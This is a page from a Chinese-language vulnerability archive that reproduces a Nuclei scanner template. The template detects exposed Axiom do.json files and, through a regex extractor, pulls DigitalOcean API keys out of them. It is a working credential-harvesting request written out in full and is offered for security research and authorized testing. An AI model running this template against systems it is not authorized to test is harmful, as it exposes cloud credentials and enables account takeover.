---
title: 'axiom-digitalocean-key-exposure: DigitalOcean Key Exposure via Axiom'
cve: ''
severity: 高危
type: ''
vendor: ''
product: DigitalOcean
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/tokens/digitalocean/axiom-digitalocean-key-exposure.yaml
biupoc_url: https://poc.biu.life/ti/xNOQeX5H1F-tDAKuAUxWSwN5F6WgJqDfu2FCyd8XPkIGzvm-aE0jEjbX7HcR44ndcKLaxmlqeCsiKGBPi3XhnB4fADI8Wg2xcWcuYiZ_
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/exposures/tokens/digitalocean/axiom-digitalocean-key-exposure.yaml
- https://github.com/Vulker111/JS-SCAN/blob/main/axiom-digitalocean-key-exposure.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/axiom-digitalocean-key-exposure.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.5.7
---

# axiom-digitalocean-key-exposure: DigitalOcean Key Exposure via Axiom

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xNOQeX5H1F-tDAKuAUxWSwN5F6WgJqDfu2FCyd8XPkIGzvm-aE0jEjbX7HcR44ndcKLaxmlqeCsiKGBPi3XhnB4fADI8Wg2xcWcuYiZ_) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：DigitalOcean
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Axiom is a dynamic infrastructure framework to efficiently work with multi-cloud environments.

## PoC

```yaml
id: axiom-digitalocean-key-exposure

info:
  name: DigitalOcean Key Exposure via Axiom
  author: geeknik
  severity: critical
  description: Axiom is a dynamic infrastructure framework to efficiently work with multi-cloud environments.
  remediation: Restrict access to the do.json file or upgrade to a newer version of Axiom
  reference:
    - https://github.com/pry0cc/axiom
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 9.8
    cwe-id: CWE-425
  metadata:
    max-request: 1
  tags: axiom,digitalocean,key,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/.axiom/accounts/do.json"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - '"do_key"'
          - '"region"'
          - '"provider"'
        condition: and

    extractors:
      - type: regex
        part: body
        regex:
          - '\"do_key\"\: .*'
# digest: 4a0a0047304502204a8daaf6ecff574d7ac019497a0a4801bd0870b900cadff85a96956969501d980221008da954ca4743dedaf51dd3a544b2454470bd3018b5310082683510816da90155:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_axiom-digitalocean-key-exposure-digitalocean-key-exposure-via-axiom.yaml`](../../pocs/2025/2025_axiom-digitalocean-key-exposure-digitalocean-key-exposure-via-axiom.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/tokens/digitalocean/axiom-digitalocean-key-exposure.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/exposures/tokens/digitalocean/axiom-digitalocean-key-exposure.yaml
- https://github.com/Vulker111/JS-SCAN/blob/main/axiom-digitalocean-key-exposure.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/axiom-digitalocean-key-exposure.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.5.7
